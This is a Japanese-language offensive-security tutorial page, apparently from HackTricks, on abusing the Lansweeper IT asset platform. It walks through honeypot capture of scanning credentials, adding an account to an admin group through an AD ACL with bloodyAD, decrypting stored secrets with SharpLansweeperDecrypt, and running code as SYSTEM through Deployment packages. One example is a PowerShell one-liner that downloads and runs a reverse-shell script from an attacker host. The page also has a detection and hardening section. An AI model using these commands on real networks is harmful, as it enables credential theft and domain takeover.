# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Lansweeperの悪用：認証情報の窃取、シークレットの復号、デプロイ機能を介したRCE

{{#include ../../banners/hacktricks-training.md}}

Lansweeperは、Windows上に導入され、Active Directoryと統合されることの多い、IT資産の検出・インベントリ管理プラットフォームです。Lansweeperに設定された認証情報は、スキャンエンジンがSSH、SMB/WMI、WinRMなどのプロトコルを通じて資産に認証する際に使用されます。設定ミスがあると、次のようなことが頻繁に可能になります。

- スキャン対象を攻撃者が制御するホスト（ハニーポット）にリダイレクトし、認証情報を傍受する
- Lansweeper関連グループによって公開されているAD ACLを悪用して、リモートアクセスを獲得する
- ホスト上でLansweeperに設定されたシークレット（接続文字列や保存済みのスキャン認証情報）を復号する
- Deployment機能を介して管理対象エンドポイントでコードを実行する（多くの場合、SYSTEMとして実行）

このページでは、エンゲージメント中にこうした挙動を悪用するための、実践的な攻撃手順とコマンドをまとめています。

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) ハニーポット経由でスキャン用認証情報を窃取する（SSHの例）

概要：自分のホストを指すScanning Targetを作成し、既存のScanning Credentialsを割り当てます。スキャンが実行されると、Lansweeperはそれらの認証情報を使って認証を試み、ハニーポットでその情報を取得できます。<sup>[[1]](#references)</sup>

手順の概要（Web UI）：
- スキャン → スキャン対象 → スキャン対象を追加
  - 種類：IP Range（またはSingle IP）＝自分のVPN IP
  - 到達可能なSSHポートを設定する（例：22番ポートがブロックされている場合は2022番）
  - スケジュールを無効にして、手動で実行する
- Scanning → Scanning Credentials → Linux/SSHの認証情報が存在することを確認し、新しいターゲットに割り当てる（必要に応じてすべて有効化）
- ターゲットの「Scan now」をクリック
- SSHハニーポットを実行し、試行されたユーザー名とパスワードを取得する

sshesameを使った例：<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

取得した認証情報をDCのサービスで検証する：

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

説明
- 他のプロトコルは同じではありません。SMB/WinRMのリスナーで通常取得されるのは、平文パスワードではなくNTLMチャレンジレスポンスです。これを解読またはリレーできるかどうかは、ネゴシエートされたプロトコルの保護機能によります。[ネットワークポイズニングとリレー攻撃](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)を参照してください。SSHのパスワード認証は、通常、最も簡単に平文で取得できるケースです。
- SSHの公開鍵認証でサーバーに公開されるのは、ユーザー名と公開鍵のフィンガープリントであり、**秘密鍵**やそのパスフレーズではありません。ハニーポットでそれらが明らかになると期待するのではなく、侵害したLansweeperサーバーから鍵ベースの認証情報を回収してください。<sup>[[2]](#references)</sup>
- 多くのスキャナーは、RebexSSHなどの固有のクライアントバナーを名乗り、uname、whoamiなどの無害なコマンドを試行します。

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>認証情報の選択順序は重要

再スキャンでは、Lansweeperはまず、その資産で最後に成功した認証情報を再試行し、次に明示的にマッピングされた認証情報を設定順に試し、最後に同じ種類のグローバル認証情報を試します。そのため、最初のパスワード認証を受け入れるハニーポットでは、通常、後続のフォールバック認証情報は観測できません。許可を得た認証情報経路の評価中に、フォールバックの全順序を検証することが目的なら、試行を記録して拒否してください。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) AD ACLの悪用：アプリ管理者グループに自分を追加してリモートアクセスを取得する

BloodHoundを使って、侵害したアカウントが持つ実効権限を列挙します。よく見られるのは、スキャナー固有またはアプリ固有のグループ（例：「Lansweeper Discovery」）が、特権グループ（例：「Lansweeper Admins」）に対するGenericAll権限を持つケースです。特権グループが「Remote Management Users」のメンバーでもある場合、自分を追加すればWinRMを利用できるようになります。<sup>[[1]](#references)[[5]](#references)</sup>

収集例：

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

BloodyAD（Linux）でグループに対するGenericAll権限を悪用する：<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

次に、対話型シェルを取得します：

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

ヒント：Kerberosの操作では時刻が重要です。KRB_AP_ERR_SKEWが発生した場合は、まずDCと時刻を同期してください：

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) ホスト上でLansweeperに設定されたシークレットを復号する

Lansweeperサーバーでは、ASP.NETサイトに通常、暗号化された接続文字列と、アプリケーションが使用する対称鍵が保存されています。適切なローカルアクセス権があれば、DB接続文字列を復号し、保存されているスキャン用認証情報を抽出できます。<sup>[[1]](#references)</sup>

一般的な保存場所：
- Web設定ファイル：`C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- アプリケーションキー：`C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

SharpLansweeperDecryptを使うと、保存された認証情報の復号とダンプを自動化できます。引数を指定しない場合、現在の実行ファイルは`web.config`を復号してデータベースに接続し、設定済みのスキャン用認証情報をすべてダンプします。暗号化された値とキーファイルが手元にある場合は、`-e`を使ってオフラインまたは手動で復号することもできます：<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

出力には、DB接続の詳細と、ネットワーク全体で使われるWindowsおよびLinuxアカウントなどのスキャン用認証情報が平文で含まれます。これらのアカウントは、ドメイン内ホストで高いローカル権限を持つことがよくあります：

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

復元したWindowsスキャン用認証情報を使って、特権アクセスを取得します：

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper DeploymentからSYSTEM権限でリモートコード実行

「Lansweeper Admins」のメンバーであれば、Web UIからDeploymentとConfigurationを利用できます。［Deployment］→［Deployment packages］では、対象資産上で任意のコマンドを実行するパッケージを作成できます。Lansweeperは管理者用のスキャン認証情報を使って対象のタスク スケジューラと`C$`にアクセスし、デプロイ用のタスクを作成します。パッケージで実行モードに**System Account**を使用すると、ペイロードは`NT AUTHORITY\SYSTEM`として実行されます。他の実行モードでは、マッピングされたスキャン認証情報または現在ログオンしているユーザーを使用できます。そのため、SYSTEMで実行されると思い込まず、選択したモードを確認してください。<sup>[[1]](#references)[[7]](#references)</sup>

大まかな手順：
- PowerShellまたはcmdのワンライナー（リバースシェル、ユーザー追加など）を実行する新しいDeploymentパッケージを作成します。
- 目的の資産（例：Lansweeperが実行されているドメイン コントローラー／ホスト）を対象にして、［Deploy/Run now］をクリックします。
- SYSTEMとしてシェルを取得します。

ペイロードの例（PowerShell）：

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- デプロイ操作は目立ちやすく、LansweeperとWindowsのイベントログに記録が残ります。慎重に使用してください。

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>デプロイの痕跡と2つ目の認証情報漏えいポイント

スキャナーは`C$`経由で、デプロイ実行ファイルを`C:\Windows\LSDeployment`に書き込みます。パッケージファイルは通常、`DefaultPackageShare$`（実体は`C:\Program Files (x86)\Lansweeper\PackageShare`）またはIP範囲固有のパッケージ共有から読み込まれます。重要な点として、Lansweeperの説明によると、パッケージ共有の認証情報は**デプロイを受けるすべてのコンピューターのレジストリに、可逆暗号化された形式で保存されます**。侵害された管理対象エンドポイントは、その共有アカウントの情報が漏えいする可能性のある場所として扱ってください。また、Lansweeperのアクティビティを再構成する際は、デプロイ ディレクトリ、スケジュールされたタスクの履歴、設定済みのパッケージ共有を調査してください。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>検知と強化

- 匿名のSMB列挙を制限または無効化します。RIDサイクリングとLansweeper共有への異常なアクセスを監視します。
- 送信制御：スキャナーホストからの送信SSH／SMB／WinRMをブロックするか、厳しく制限します。標準外のポート（例：2022）や、Rebexのような不審なクライアント バナーを検知してアラートを出します。
- `Website\\web.config`と`Key\\Encryption.txt`を保護します。シークレットは外部の保管庫に移し、漏えいした場合はローテーションします。可能であれば、最小限の権限を持つサービス アカウントやgMSAの利用を検討してください。
- ADの監視：Lansweeper関連グループ（例：「Lansweeper Admins」「Remote Management Users」）への変更、および特権グループのメンバーシップに対するGenericAll／Write権限を付与するACL変更を検知してアラートを出します。
- Deploymentパッケージの作成、変更、実行を監査し、新しいリモート スケジュール タスクと`C:\Windows\LSDeployment`への書き込みを関連付けます。`cmd.exe`／`powershell.exe`を起動するパッケージや、予期しない送信接続に対してアラートを出します。
- パッケージ共有の認証情報には**読み取りと実行**の権限のみを付与し、管理目的で使い回さないでください。実用上可能であれば、エージェントベースのインベントリを優先してください。すべてのコンピューターがエージェントでスキャンされ、デプロイ モジュールを使用しない場合、Lansweeperはコンピューターのスキャン認証情報を保存する必要はありません。<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>関連トピック
- [SMB/LSA/SAMRの列挙とRIDサイクリング](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos認証とクロックスキューに関する考慮事項](kerberos-authentication.md)
- [BloodHoundによるパス分析](bloodhound.md)
- [WinRMの使用と横方向の移動](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>参考資料
- [1] [HTB: Sweep — Lansweeperのスキャン、AD ACL、シークレットを悪用してDCを掌握する（0xdf）](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame（SSHハニーポット）](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [スキャン用認証情報の作成とマッピング — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [デプロイ要件 — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
